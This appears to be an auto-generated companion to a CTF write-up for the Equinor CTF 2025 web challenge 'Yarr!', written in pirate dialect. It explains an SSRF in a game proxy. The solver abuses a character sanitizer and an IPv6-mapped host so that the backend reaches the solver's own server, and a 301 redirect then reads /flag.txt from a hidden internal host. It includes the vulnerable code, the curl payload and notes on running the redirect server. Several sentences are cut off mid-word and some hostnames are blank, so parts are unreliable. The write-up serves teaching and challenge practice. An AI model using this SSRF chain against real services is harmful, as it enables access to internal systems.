# Yarr!

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-A25709BA3F9F0CEA`
> Repository: ept-team/equinor-ctf-2025
> Original path: writeups/web/Yarr!/Iku-toppene/README.md
> Source: https://github.com/ept-team/equinor-ctf-2025/blob/98ff144e0fb6b99be4d85ddb6eaa17aa6a81568d/writeups/web/Yarr!/Iku-toppene/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `general`
**Platform:** Equinor CTF 2025
**Difficulty:** 

## Description

Ahoy! In dis CTF challenge, we be handed a wee web service dat proxies requests to a set o' pirate-themed games. The frontend exposes a URL o' the form: https://ikutoppene-xxxxxxxx-yarr.ept.gg//. Below deck, the backend grabs the name 'an fetches http://.games.ept:80/. Thar be a handful o' honest games (like treasure, barrels, kraken), but there also be a hidden virtual host: Dis hidden host serves /flag.txt, the treasure we crave. The grand plan be: We command the game part o' the hostname. We can nah directly set the path ('tis always / in the backend). We must twist this control so the internal service fetches /flag.txt from x.marks.the.spot.ept.

## Concept

Relevant parts o' main.py: Key observations fer the crew: We hold full sway over game (aside from the proxy regex an' sanitizer), an' it be interpolated directly straight into the URL. Tryin' to escape with @, / or # fails cause o' the sanitizer an' the proxy normalizes the path clean also. The sanitizer be a soggy biscuit: it swaps forbidden characters fer . instead o' scuttlin' 'em, lettin' us reshape the host to taste. The backend always asks fer / from the chosen host, so shoutin' x.marks.the.spot.ept/flag.txt as the game ain't possible'; the game slice becomes part o' the host while the path stays nailed at /. aiohttp's ClientSession.get follows redirects (allow_redirects=True), so any

## Objective

Reproduce the documented solution for Yarr! and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Team: Iku-toppene 🐮
- Challenge overview
- Source code analysis
- Redirect for flag

## Tools

curl, python, nslookup

## Phases

### analysis: Team: Iku-toppene 🐮

Author: Shirajuki

**Expected:** Ahoy! I made a service t' host all me fav'rit pirate games from me youth.
But arr, they were nah as jolly as I remembered 'em. Could ye help me find me treasure?
Remember dat X marks the spot.

### analysis: Challenge overview

Ahoy! In dis CTF challenge, we be handed a wee web service dat proxies requests to a set o' pirate-themed games. The frontend exposes a URL o' the form: https://ikutoppene-xxxxxxxx-yarr.ept.gg//. Below deck, the backend grabs the name 'an fetches http://.games.ept:80/. Thar be a handful o' honest games (like treasure, barrels, kraken), but there also be a hidden virtual host: Dis hidden host serves /flag.txt, the treasure we crave. The grand plan be: We command the game part o' the hostname. We

**Expected:** server_name x.marks.the.spot.ept;
root /app/secrets/;

### exploitation: Source code analysis

Relevant parts o' main.py: Key observations fer the crew: We hold full sway over game (aside from the proxy regex an' sanitizer), an' it be interpolated directly straight into the URL. Tryin' to escape with @, / or # fails cause o' the sanitizer an' the proxy normalizes the path clean also. The sanitizer be a soggy biscuit: it swaps forbidden characters fer . instead o' scuttlin' 'em, lettin' us reshape the host to taste. The backend always asks fer / from the chosen host, so shoutin' x.marks.th

```py
def filter_bad_characters(text):
    for forbidden_char in ";?@":
        text = text.replace(forbidden_char, ".")
    return text

async def fetch_game(request):
    game = filter_bad_characters(request.match_info["game"])
    print(f"http://{game}.games.ept:80/", flush=True)

    connector = TCPConnector(ssl=False)

    async with ClientSession(connector=connector) as session:
        try:
            async with session.get(f"http://{game}.games.ept:80/") as response:
                text = await response.text()
                return web.Response(text=text, content_type="text/html")
        except Exception as e:
            return web.Response(text=f"Error fetching game '{game}': {str(e)}", status=500)
```

### flag_recovery: Redirect for flag

Since we can make the backend connect t' our server (via dis IPv6 trick), 'n 'cause it follows redirects, the final exploit chain be: 1. We run a wee HTTP server on our own box that always redirects t' the flag: http://x.marks.the.spot.ept/flag.txt. 2. We point the t' our server usin' the IPv6 address trick. 3. The backend fetches http://[].games.ept/. 4. Our server returns a 301 Location: http://x.marks.the.spot.ept/flag.txt. 5. aiohttp follows dis redirect 'n fetches /flag.txt from the interna

```bash
sudo python3 server.py &
nslookup ikutoppene-9297aa7d-eptbox.eptc.tf
Server:         {target_ip}
Address:        {target_ip}#53

Non-authoritative answer:
Name:   ikutoppene-xxxxxxxx-eptbox.eptc.tf
Address: {target_ip}

curl 'https://ikutoppene-xxxxxxxx-yarr.ept.gg/[::ffff:3;123;45;67]/' --path-as-is
<REDACTED_FLAG>
```

**Expected:** returns a 301 Location: http://x.

## Source

- Repository: `ept-team/equinor-ctf-2025`
- Path: `writeups/web/Yarr!/Iku-toppene/README.md`
- Commit: `98ff144e0fb6b99be4d85ddb6eaa17aa6a81568d`
- URL: https://github.com/ept-team/equinor-ctf-2025/blob/98ff144e0fb6b99be4d85ddb6eaa17aa6a81568d/writeups/web/Yarr!/Iku-toppene/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
